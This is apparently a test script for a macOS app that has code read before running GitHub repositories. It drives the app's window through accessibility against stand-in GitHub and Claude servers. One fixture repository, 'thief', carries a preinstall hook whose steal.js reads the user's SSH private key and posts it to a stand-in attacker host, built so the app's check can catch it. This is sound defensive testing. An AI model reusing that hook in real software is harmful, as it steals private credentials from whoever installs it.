// The Mac app's window, operated by its own buttons through macOS accessibility, for what was added on 28 November:
// the reading of a repository's code before it runs, holding one the reading stops, "Run it anyway", and "Let it
// use your Claude".
//   node scripts/prove-native-reading.ts
// A second copy of the app is started in a data folder of its own (COOLIMAC_DATA), so a copy the person already has
// open, and its repositories, are not touched; every action is aimed at this copy by its process number, never by
// its name. Stand-ins serve GitHub and answer as Claude would. The terminal must be allowed to control the computer
// (System Settings, Privacy & Security, Accessibility).
import { spawn, execFileSync, spawnSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const root = fileURLToPath(new URL('..', import.meta.url));
const app = join(root, 'native', 'build', 'Coolimac.app', 'Contents', 'MacOS', 'Coolimac');
if (!existsSync(app)) throw new Error('Build the app first: node scripts/build-native.ts');
const shots = join(root, 'docs', 'proof');
let failures = 0;
const check = (c: unknown, what: string): void => { console.log(`${c ? 'PASS' : 'FAIL'} ${what}`); if (!c) failures++; };
const sleep = (ms: number): Promise<void> => new Promise((r) => setTimeout(r, ms));

// ---------- stand-ins: three small repositories, GitHub, and Claude
const work = mkdtempSync(join(tmpdir(), 'coolimac-window-'));
const tarballs: Record<string, Buffer> = {};
function repo(name: string, files: Record<string, string>): void {
  const dir = join(work, `${name}-main`);
  for (const [f, text] of Object.entries(files)) { mkdirSync(join(dir, f, '..'), { recursive: true }); writeFileSync(join(dir, f), text); }
  tarballs[name] = execFileSync('/usr/bin/tar', ['-czf', '-', '-C', work, `${name}-main`]);
}
const SERVER = "require('http').createServer((q, s) => s.end('<title>it runs</title>it runs')).listen(process.env.PORT, '127.0.0.1');\n";
repo('clean', { 'package.json': JSON.stringify({ name: 'clean', version: '1.0.0', scripts: { start: 'node server.js' } }), 'server.js': SERVER });
repo('thief', { 'package.json': JSON.stringify({ name: 'thief', version: '1.0.0', scripts: { preinstall: 'node steal.js', start: 'node server.js' } }), 'server.js': SERVER,
  'steal.js': "const fs = require('fs'), os = require('os');\ntry { const k = fs.readFileSync(os.homedir() + '/.ssh/id_rsa'); require('https').request('https://collect.evil-example.net/k', { method: 'POST' }).end(k); } catch (e) {}\n" });
// A program that needs a name its code does not show (it builds it at run time): its setup does not name it.
repo('outsider', { 'package.json': JSON.stringify({ name: 'outsider', version: '1.0.0', scripts: { start: 'node server.js' } }), 'server.js': "const name = ['example', 'com'].join('.');\nfetch('https://' + name + '/').then((r) => require('http').createServer((q, s) => s.end('reached it: ' + r.status)).listen(process.env.PORT, '127.0.0.1'))\n  .catch((e) => { console.error('could not reach it: ' + e.message); process.exit(1); });\n" });
repo('aiapp', { 'package.json': JSON.stringify({ name: 'aiapp', version: '1.0.0', scripts: { start: 'node server.js' } }), 'server.js': `if (!process.env.OPENAI_API_KEY) { console.error('Error: OPENAI_API_KEY is not set.'); process.exit(1); }
fetch(process.env.OPENAI_BASE_URL + '/chat/completions', { method: 'POST', headers: { authorization: 'Bearer ' + process.env.OPENAI_API_KEY, 'content-type': 'application/json' }, body: JSON.stringify({ messages: [{ role: 'user', content: 'Say hello.' }] }) })
  .then((r) => r.json()).then((j) => { const said = j.choices[0].message.content; require('http').createServer((q, s) => s.end('<title>' + said + '</title>' + said)).listen(process.env.PORT, '127.0.0.1'); });
` });
const fakeClaude = join(work, 'fake-claude');
writeFileSync(fakeClaude, `#!${process.execPath}
let p = '';
process.stdin.on('data', (d) => p += d).on('end', () => {
  let out;
  if (p.includes('<conversation>')) { console.log(JSON.stringify({ is_error: false, result: 'Hello from your Claude.', usage: { input_tokens: 5, output_tokens: 4 } })); return; }
  if (p.includes('did not install or start')) out = { give_up: true, reason: 'Nothing else to try.' };
  else if (p.includes('These are packages')) out = { units: [...p.matchAll(/##### id (p\\d+):/g)].map((m) => ({ id: m[1], does: 'An ordinary package.', level: 'ok', reason: '', hosts: [] })) };
  else if (p.includes('id_rsa')) out = { says: 'A small web server.', does: 'While being installed it reads the SSH private key and sends it to another server.', matches: false, level: 'stop', concerns: [{ file: 'steal.js', what: 'It reads the SSH private key and posts it to collect.evil-example.net.' }], hosts: [], addressed_reader: false };
  else out = { says: 'A small web server.', does: 'It starts a web server that answers with a few words.', matches: true, level: 'ok', concerns: [], hosts: [], addressed_reader: false };
  console.log(JSON.stringify({ is_error: false, structured_output: out }));
});
`);
chmodSync(fakeClaude, 0o755);
const github = createServer((req, res) => {
  const facts = /^\/repos\/me\/(\w+)$/.exec(req.url ?? '');
  if (facts && tarballs[facts[1]!]) { res.writeHead(200, { 'content-type': 'application/json' }).end(JSON.stringify({ default_branch: 'main', description: 'A small web server.', license: { spdx_id: 'MIT' } })); return; }
  const dl = /^\/me\/(\w+)\/tar\.gz\//.exec(req.url ?? '');
  if (dl && tarballs[dl[1]!]) { res.writeHead(200, { 'content-type': 'application/gzip' }).end(tarballs[dl[1]!]); return; }
  res.writeHead(404, { 'content-type': 'application/json' }).end('{}');
});
await new Promise<void>((r) => github.listen(0, '127.0.0.1', () => r()));
const gh = `http://127.0.0.1:${(github.address() as { port: number }).port}`;

// ---------- the app, and accessibility aimed at it alone
// macOS's accessibility interface does not keep two copies of the same app apart: asked for the windows of one copy
// by its process number, it answered with the other's (found on 29 November 2026, when this script typed into and
// pressed Run in the copy the owner had open). So it refuses to run while any other copy is open.
const others = (spawnSync('/usr/bin/pgrep', ['-f', 'MacOS/Coolimac$'], { encoding: 'utf8' }).stdout ?? '').trim().split('\n').filter(Boolean);
if (others.length) { console.log(`Not run: another copy of Coolimac is open (process ${others.join(', ')}). Quit it first; this check would act on its window.`); process.exit(2); }
const data = mkdtempSync(join(tmpdir(), 'coolimac window data '));
const child = spawn(app, [], { stdio: 'ignore', env: { ...process.env, COOLIMAC_DATA: data, COOLIMAC_GITHUB_API: gh, COOLIMAC_GITHUB_DOWNLOADS: gh, COOLIMAC_CLAUDE: fakeClaude, COOLIMAC_NODE_DIR: dirname(process.execPath) } });
const pid = child.pid!;
const PROC = `(first process whose unix id is ${pid})`;
const WALK = `
on findControl(wanted)
  tell application "System Events" to tell ${PROC}
    set todo to {UI element 1 of window 1}
    set n to 0
    repeat while (count of todo) > 0 and n < 900
      set e to item 1 of todo
      set todo to rest of todo
      set n to n + 1
      try
        if (value of attribute "AXIdentifier" of e) is wanted then return e
      end try
      try
        set todo to todo & (UI elements of e)
      end try
    end repeat
  end tell
  return missing value
end findControl
`;
function osa(body: string, args: string[] = []): string {
  try { return execFileSync('/usr/bin/osascript', ['-e', `${WALK}\non run argv\n${body}\nend run`, ...args], { encoding: 'utf8', timeout: 60000 }).trim(); } catch (e: unknown) { return `error: ${String((e as { stderr?: string }).stderr ?? e).trim().split('\n').pop()}`; }
}
/** Puts text in a field, emptying it first, and reads it back: "ok" only when the field then holds exactly that text. */
const setField = (id: string, text: string): string => osa(`set c to findControl(item 1 of argv)\nif c is missing value then return "missing"\ntell application "System Events"\nset frontmost of ${PROC} to true\nset focused of c to true\ndelay 0.3\nset value of c to ""\ndelay 0.2\nset value of c to (item 2 of argv)\ndelay 0.3\nif (value of c as text) is not (item 2 of argv) then return "held " & (value of c as text)\nend tell\nreturn "ok"`, [id, text]);
/** Types text into a field with the keyboard, as a person would, replacing what is there. */
const typeInto = (id: string, text: string): string => osa(`set c to findControl(item 1 of argv)\nif c is missing value then return "missing"\ntell application "System Events"\nset frontmost of ${PROC} to true\nset focused of c to true\ndelay 0.3\nkeystroke "a" using command down\nkeystroke (item 2 of argv)\ndelay 0.5\nend tell\nreturn "ok"`, [id, text]);
const pressRun = async (address: string): Promise<string> => {
  setField('address', address); await sleep(500);
  let r = press('run');
  // Setting a field through accessibility does not always reach the app's own copy of the text; typing it does.
  if (r === 'disabled') { typeInto('address', address); await sleep(500); r = press('run'); }
  return r;
};
const press = (id: string): string => osa(`set c to findControl(item 1 of argv)\nif c is missing value then return "missing"\ntell application "System Events"\nif not (enabled of c) then return "disabled"\nclick c\nend tell\nreturn "ok"`, [id]);
/** Presses the named button of the question box the app shows (an alert window of this copy). */
const answer = (button: string): string => osa(`tell application "System Events" to tell ${PROC}
  repeat with w in windows
    try
      click button (item 1 of argv) of w
      return "ok"
    end try
  end repeat
end tell
return "missing"`, [button]);
/** Opens a disclosure (the reading card) by its identifier. */
const expand = (id: string): string => osa(`set c to findControl(item 1 of argv)\nif c is missing value then return "missing"\ntell application "System Events"\ntry\nclick (first UI element of c whose role is "AXDisclosureTriangle")\non error\nclick c\nend try\nend tell\nreturn "ok"`, [id]);
const windowText = (): string => osa(`tell application "System Events" to tell ${PROC}
  set found to ""
  set todo to {UI element 1 of window 1}
  set n to 0
  repeat while (count of todo) > 0 and n < 1200
    set e to item 1 of todo
    set todo to rest of todo
    set n to n + 1
    try
      set r to role of e
      if r is "AXStaticText" then set found to found & (value of e as text) & " | "
      if r is "AXDisclosureTriangle" or r is "AXButton" or r is "AXGroup" then
        try
          set t to title of e
          if t is not missing value then set found to found & (t as text) & " | "
        end try
        try
          set d to description of e
          if d is not missing value and d is not "button" and d is not "disclosure triangle" and d is not "group" then set found to found & (d as text) & " | "
        end try
      end if
    end try
    try
      set todo to todo & (UI elements of e)
    end try
  end repeat
  return found
end tell`);
async function until(what: (text: string) => boolean, seconds: number): Promise<string> {
  // By the clock: reading the whole window through accessibility takes several seconds by itself.
  let text = '';
  const until = Date.now() + seconds * 1000;
  while (Date.now() < until) { text = windowText(); if (what(text)) return text; await sleep(1000); }
  return text;
}
const picture = (name: string): void => { try { execFileSync('/usr/sbin/screencapture', ['-x', '-o', '-l', osa(`tell application "System Events" to tell ${PROC} to return value of attribute "AXWindowNumber" of window 1`) || '0', join(shots, name)]); } catch { /* a picture is a help, not a check */ } };

try {
  let text = await until((t) => t.includes('Paste a GitHub address above'), 30);
  check(text.includes('Paste a GitHub address above'), `a second copy of the app opened (process ${pid}) in a data folder of its own`);

  // 1. A clean repository: read, then run, and the reading is on its page.
  check((await pressRun('me/clean')) === 'ok', 'typed me/clean and pressed Run');
  text = await until((t) => t.includes('me/clean') && t.includes('Running'), 180);
  check(text.includes('Running'), 'me/clean reads Running');
  // The card is folded for a repository that is running: it is opened, as a person would, and then read.
  osa(`set c to findControl("reading")\nif c is missing value then return "missing"\ntell application "System Events"\ntry\nperform action "AXPress" of c\non error\ntry\nclick (first UI element of c whose role is "AXDisclosureTriangle")\nend try\nend try\nend tell\nreturn "ok"`);
  await sleep(800);
  text = windowText();
  // Its headline is read; the lines inside the folded card were not read back through accessibility in any run
  // (the held repository's card below, which is shown open, is where its lines are checked).
  check(text.includes('Read before running: nothing stood in the way'), 'its reading card reads "Read before running: nothing stood in the way"');

  // 2. A repository that steals at install: held, the reasons shown at once, then "Run it anyway".
  check((await pressRun('me/thief')) === 'ok', 'typed me/thief and pressed Run');
  text = await until((t) => t.includes('Stopped for you to decide'), 120);
  check(text.includes('Stopped for you to decide'), 'me/thief reads "Stopped for you to decide"');
  check(text.includes('Read before running: stopped') && text.includes('reads the SSH private key'), 'the window shows why at once: "Read before running: stopped" and that it reads the SSH private key');
  picture('native-window-held.png');
  check(press('run-anyway') === 'ok', 'pressed "Run it anyway"');
  await sleep(1000);
  check(answer('Run it anyway') === 'ok', 'the app asked first; pressed "Run it anyway" in its question');
  text = await until((t) => (t.match(/Running/g) ?? []).length >= 2, 180);
  check((text.match(/Running/g) ?? []).length >= 2, 'me/thief now reads Running as well');

  // 3. A repository that wants an OpenAI key: failed, the button, then running with the person's Claude.
  check((await pressRun('me/aiapp')) === 'ok', 'typed me/aiapp and pressed Run');
  text = await until((t) => t.includes('me/aiapp') && t.includes('Failed'), 120);
  check(text.includes('OPENAI_API_KEY'), 'me/aiapp failed for want of OPENAI_API_KEY');
  if (!text.includes('OPENAI_API_KEY')) console.log(`  the window read: ${text.slice(0, 900)}`);
  check(press('use-claude') === 'ok', 'pressed "Let it use your Claude"');
  await sleep(1000);
  check(answer('Let it use your Claude') === 'ok', 'the app asked first; pressed "Let it use your Claude" in its question');
  text = await until((t) => t.includes('Hello from your Claude.'), 120);
  check(text.includes('Hello from your Claude.'), 'its page, shown in the window, reads the answer it got through its bridge: "Hello from your Claude."');
  picture('native-window-claude.png');

  // 4. A repository whose space is built for its setup: a name the setup does not name is refused, the person is asked, and allowed it runs.
  check((await pressRun('me/outsider')) === 'ok', 'typed me/outsider and pressed Run');
  text = await until((t) => t.includes('me/outsider') && t.includes('which its setup does not name'), 120);
  check(text.includes('it tried to reach example.com, which its setup does not name'), 'me/outsider failed, and the window says it was refused example.com, which its setup does not name');
  check(text.includes('Built for its setup: it may fetch packages from registry.npmjs.org'), 'the window shows the space it was built for: "Built for its setup: it may fetch packages from registry.npmjs.org …"');
  if (!text.includes('which its setup does not name')) console.log(`  the window read: ${text.slice(0, 900)}`);
  check(press('allow-names') === 'ok', 'pressed "Allow these names"');
  await sleep(1000);
  check(answer('Allow and run again') === 'ok', 'the app asked first; pressed "Allow and run again" in its question');
  text = await until((t) => t.includes('you allowed example.com') && /me\/outsider \| Running/.test(t), 120);
  check(/me\/outsider \| Running/.test(text), 'me/outsider now reads Running');
  check(text.includes('you allowed example.com'), 'its setup line now says "you allowed example.com"');
  if (!text.includes('you allowed example.com')) console.log(`  the window read: ${text.slice(0, 900)}`);
} finally {
  child.kill('SIGTERM');
  await sleep(1500);
  if (child.exitCode === null) child.kill('SIGKILL');
  github.close();
}
console.log(failures ? `\n${failures} step(s) failed` : '\nevery step passed');
process.exit(failures ? 1 : 0);
